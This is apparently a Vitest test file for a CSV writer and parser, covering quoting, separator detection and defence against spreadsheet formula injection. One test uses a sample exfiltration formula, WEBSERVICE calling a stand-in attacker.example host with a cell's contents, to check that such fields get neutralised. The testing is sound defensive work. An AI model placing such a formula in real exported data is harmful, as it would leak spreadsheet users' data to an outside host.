import { describe, expect, it } from "vitest";
import { parseCsv, toCsv } from "./csv";

describe("toCsv", () => {
  it("joins plain fields with commas and rows with CRLF", () => {
    expect(
      toCsv([
        ["a", "b"],
        ["c", "d"],
      ]),
    ).toBe("a,b\r\nc,d");
  });

  it("quotes fields containing a comma so columns do not shift", () => {
    expect(toCsv([["Doe, John", "x"]])).toBe('"Doe, John",x');
  });

  it("doubles embedded quotes", () => {
    expect(toCsv([['say "hi"']])).toBe('"say ""hi"""');
  });

  it("quotes fields containing line breaks", () => {
    expect(toCsv([["a\nb", "c\rd"]])).toBe('"a\nb","c\rd"');
  });

  it.each([
    "=",
    "+",
    "-",
    "@",
    "\t",
    "\r",
  ])("neutralises a field starting with %j so spreadsheets do not evaluate it", (prefix) => {
    const [field] = toCsv([[`${prefix}1+1`]]).split(",");
    expect(field?.replace(/^"/, "")).toMatch(/^'/);
  });

  it("neutralises a formula that also needs quoting", () => {
    expect(toCsv([['=WEBSERVICE("https://attacker.example/leak?"&A1)']])).toBe(
      '"\'=WEBSERVICE(""https://attacker.example/leak?""&A1)"',
    );
  });

  it("leaves # and other characters untouched", () => {
    expect(toCsv([["Team #1"]])).toBe("Team #1");
  });
});

describe("parseCsv", () => {
  it("reads quoted fields with separators, quotes and line breaks", () => {
    expect(parseCsv('name,email\r\n"Smith, ""Jess""\nJ",a@b.co\r\n')).toEqual([
      ["name", "email"],
      ['Smith, "Jess"\nJ', "a@b.co"],
    ]);
  });

  it.each([";", "\t"])("detects %j as the separator", (delimiter) => {
    expect(parseCsv(`name${delimiter}email\nJess${delimiter}a@b.co`)).toEqual([
      ["name", "email"],
      ["Jess", "a@b.co"],
    ]);
  });

  it("drops the BOM, blank rows and padding", () => {
    expect(parseCsv("﻿name, email\n\n,\n Jess , a@b.co \n")).toEqual([
      ["name", "email"],
      ["Jess", "a@b.co"],
    ]);
  });

  it("keeps an empty first field in a file separated by tabs", () => {
    expect(parseCsv("\n\ta@b.co\nSam\tsam@b.co")).toEqual([
      ["", "a@b.co"],
      ["Sam", "sam@b.co"],
    ]);
  });

  it("returns nothing for an empty file", () => {
    expect(parseCsv("")).toEqual([]);
  });
});
